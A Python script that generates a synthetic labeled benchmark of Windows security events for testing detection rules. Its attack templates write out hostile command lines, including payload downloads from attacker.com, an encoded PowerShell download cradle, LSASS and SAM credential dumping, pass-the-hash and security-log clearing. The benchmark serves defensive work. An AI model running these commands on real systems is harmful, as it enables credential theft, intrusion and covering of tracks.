"""
GhostRoute — Synthetic Benchmark Dataset Generator
=================================================
Generates a labeled benchmark dataset (1,000 events: 750 benign, 250 malicious)
in `datasets/benchmark/labeled_canonical.jsonl` for exact metric evaluation
without modifying real/lab datasets like GOAD.
"""

import json
import random
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

BENCHMARK_DIR = Path("datasets/benchmark")
BENCHMARK_DIR.mkdir(parents=True, exist_ok=True)

OUTPUT_CANONICAL = BENCHMARK_DIR / "labeled_canonical.jsonl"

BENIGN_USERS = ["alice.smith", "bob.jones", "charlie.brown", "david.wilson", "eva.davis", "frank.miller"]
BENIGN_HOSTS = ["WORKSTATION01", "WORKSTATION02", "WORKSTATION03", "FILESERVER01", "WEB01"]
BENIGN_PROCESSES = [
    ("C:\\Windows\\System32\\svchost.exe", None, None),
    ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "C:\\Windows\\explorer.exe", "chrome.exe --type=renderer"),
    ("C:\\Windows\\System32\\notepad.exe", "C:\\Windows\\explorer.exe", "notepad.exe C:\\Docs\\notes.txt"),
    ("C:\\Windows\\System32\\cmd.exe", "C:\\Windows\\explorer.exe", "cmd.exe /c dir C:\\Users"),
    ("C:\\Windows\\System32\\taskhostw.exe", "C:\\Windows\\System32\\services.exe", "taskhostw.exe {22222222-3333-4444-5555-666666666666}"),
]

ATTACK_TEMPLATES = [
    {
        "technique_label": "T1021.002",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\PSEXESVC.exe",
        "parent_process": "C:\\Windows\\System32\\services.exe",
        "command_line": "psexec \\\\DC01 -s cmd.exe",
        "expected_rule": "Suspicious PsExec Execution",
    },
    {
        "technique_label": "T1047",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\wmic.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "wmic /node:10.0.0.5 process call create \"cmd.exe /c calc.exe\"",
        "expected_rule": "WMI Command Execution",
    },
    {
        "technique_label": "T1021.006",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\wsmprovhost.exe",
        "parent_process": "C:\\Windows\\System32\\svchost.exe",
        "command_line": "winrm invoke Create wmi/root/cimv2/Win32_Process",
        "expected_rule": "WinRM Remote Command Execution",
    },
    {
        "technique_label": "T1021.001",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\mstsc.exe",
        "parent_process": "C:\\Windows\\explorer.exe",
        "command_line": "mstsc /v:10.0.0.10",
        "expected_rule": "RDP Remote Desktop Execution",
    },
    {
        "technique_label": "T1550.002",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\cmd.exe",
        "parent_process": "C:\\Users\\admin\\mimikatz.exe",
        "command_line": "sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:31d6cfe0d16ae931b73c59d7e0c089c0",
        "expected_rule": "Pass-The-Hash NTLM Authentication",
    },
    {
        "technique_label": "T1550.003",
        "event_type": "process_create",
        "process_name": "C:\\Users\\admin\\Rubeus.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "rubeus.exe ptt /ticket:doIE...",
        "expected_rule": "Pass-The-Ticket Kerberos Injection",
    },
    {
        "technique_label": "T1053.005",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\schtasks.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "schtasks /create /tn \"Update\" /tr \"powershell -enc SQBFA...\" /sc daily",
        "expected_rule": "Scheduled Task Creation for Remote Execution",
    },
    {
        "technique_label": "T1197",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\bitsadmin.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "bitsadmin /transfer myjob http://attacker.com/payload.exe C:\\temp\\payload.exe",
        "expected_rule": "BITSAdmin File Ingress Transfer",
    },
    {
        "technique_label": "T1218.005",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\mshta.exe",
        "parent_process": "C:\\Windows\\explorer.exe",
        "command_line": "mshta http://attacker.com/payload.hta",
        "expected_rule": "Mshta LOLBAS Execution",
    },
    {
        "technique_label": "T1218.011",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\rundll32.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "rundll32.exe payload.dll,Start",
        "expected_rule": "Rundll32 DLL Payload Execution",
    },
    {
        "technique_label": "T1105",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\certutil.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "certutil -urlcache -split -f http://attacker.com/b.exe b.exe",
        "expected_rule": "Certutil Utility File Download",
    },
    {
        "technique_label": "T1087.002",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\net.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "net group \"Domain Admins\" /domain",
        "expected_rule": "Active Directory Domain Discovery",
    },
    {
        "technique_label": "T1070.001",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\wevtutil.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "wevtutil cl security",
        "expected_rule": "Windows Security Event Log Cleared",
    },
    {
        "technique_label": "T1059.001",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\powershell.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "powershell.exe -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvAGEAdAB0AGEAYwBrAGUAcgAuAGMAbwBtAC8AcwBwAGEAcgBzAGUAJwApAA==",
        "expected_rule": "Encoded PowerShell Command Line Execution",
    },
    {
        "technique_label": "T1543.003",
        "event_type": "service_install",
        "process_name": "C:\\Windows\\PSEXESVC.exe",
        "parent_process": "C:\\Windows\\System32\\services.exe",
        "command_line": "C:\\Windows\\PSEXESVC.exe",
        "expected_rule": "PsExec Service Installation Event",
    },
    {
        "technique_label": "T1003.002",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\reg.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "reg save HKLM\\SAM C:\\temp\\sam.save",
        "expected_rule": "SAM/SYSTEM Registry Hive Export",
    },
    {
        "technique_label": "T1558.003",
        "event_type": "kerberos_auth",
        "process_name": None,
        "parent_process": None,
        "command_line": "Rubeus.exe kerberoast /outfile:hashes.txt",
        "expected_rule": "Kerberoasting TGS Service Ticket Request",
    },
    {
        "technique_label": "T1003.001",
        "event_type": "process_create",
        "process_name": "C:\\temp\\procdump.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "procdump.exe -ma lsass.exe lsass.dmp",
        "expected_rule": "LSASS Memory Dumping Tool Execution",
    },
    {
        "technique_label": "T1003.001",
        "event_type": "process_create",
        "process_name": "C:\\temp\\mimikatz.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit",
        "expected_rule": "LSASS Process Access (Credential Dumping)",
    },
    {
        "technique_label": "T1021.002",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\net.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "net use \\\\DC01\\admin$ /user:Administrator",
        "expected_rule": "Administrative Network Share Access",
    },
    {
        "technique_label": "T1033",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\whoami.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "whoami /all",
        "expected_rule": "System / User Identity Discovery via Whoami",
    },
    {
        "technique_label": "T1055",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\rundll32.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "inject.exe --target lsass.exe",
        "expected_rule": "Process Injection / Memory Modification",
    },
    {
        "technique_label": "T1569.002",
        "event_type": "service_install",
        "process_name": "C:\\Windows\\System32\\sc.exe",
        "parent_process": "C:\\Windows\\System32\\cmd.exe",
        "command_line": "sc create EvilService binPath= \"C:\\temp\\evil.exe\"",
        "expected_rule": "Remote Service Creation / Modification",
    },
    {
        "technique_label": "T1558.003",
        "event_type": "kerberos_auth",
        "process_name": None,
        "parent_process": None,
        "command_line": "Get-TGSTicket -SPN cifs/DC01",
        "expected_rule": "Kerberoasting Indicator (TGS Request)",
    },
    {
        "technique_label": "T1574.001",
        "event_type": "process_create",
        "process_name": "C:\\Windows\\System32\\dllhost.exe",
        "parent_process": "C:\\Windows\\explorer.exe",
        "command_line": "dllhost.exe /Processid:{E10F6C3A-0F2D-4952-BF6D-8D48B17B8F9E} sideload",
        "expected_rule": "DLL Load Hijacking Anomaly",
    },
]


def generate_benchmark_dataset(num_benign=750, num_malicious=250):
    random.seed(42)
    start_time = datetime(2026, 7, 1, 8, 0, 0, tzinfo=timezone.utc)

    events = []

    # 1. Generate Benign Events
    for i in range(num_benign):
        dt = start_time + timedelta(seconds=i * 10 + random.randint(0, 5))
        user = random.choice(BENIGN_USERS)
        host = random.choice(BENIGN_HOSTS)
        proc, parent, cmd = random.choice(BENIGN_PROCESSES)

        event_type = "process_create" if proc else random.choice(["logon", "network_connection", "file_access"])

        evt = {
            "event_id": str(uuid.uuid4()),
            "raw_event_id": str(1000 + i),
            "timestamp": dt.isoformat(),
            "source_type": "goad",
            "src_entity": user,
            "dst_entity": host if event_type in ["logon", "network_connection"] else None,
            "logon_id": f"0x{random.randint(0x1000, 0xffff):x}",
            "process_name": proc,
            "parent_process": parent,
            "command_line": cmd,
            "technique_label": None,
            "event_type": event_type,
            "extra": {
                "is_malicious": False,
                "domain": "BENCHMARK.LOCAL",
            },
        }
        events.append((dt, evt))

    # 2. Generate Malicious Events
    for i in range(num_malicious):
        dt = start_time + timedelta(seconds=random.randint(0, num_benign * 10))
        tmpl = random.choice(ATTACK_TEMPLATES)

        user = f"attacker_{random.randint(1, 5)}"
        host = f"VICTIM_{random.randint(1, 10)}"

        evt = {
            "event_id": str(uuid.uuid4()),
            "raw_event_id": str(9000 + i),
            "timestamp": dt.isoformat(),
            "source_type": "goad",
            "src_entity": user,
            "dst_entity": host,
            "logon_id": f"0x{random.randint(0x1000, 0xffff):x}",
            "process_name": tmpl["process_name"],
            "parent_process": tmpl["parent_process"],
            "command_line": tmpl["command_line"],
            "technique_label": tmpl["technique_label"],
            "event_type": tmpl["event_type"],
            "extra": {
                "is_malicious": True,
                "expected_rule": tmpl["expected_rule"],
                "domain": "BENCHMARK.LOCAL",
            },
        }
        events.append((dt, evt))

    # Sort all events chronologically
    events.sort(key=lambda x: x[0])

    with open(OUTPUT_CANONICAL, "w", encoding="utf-8") as f:
        for _, evt in events:
            f.write(json.dumps(evt) + "\n")

    print(f"Successfully generated benchmark canonical events dataset with {len(events)} events ({num_benign} benign, {num_malicious} malicious) at {OUTPUT_CANONICAL}")


if __name__ == "__main__":
    generate_benchmark_dataset()
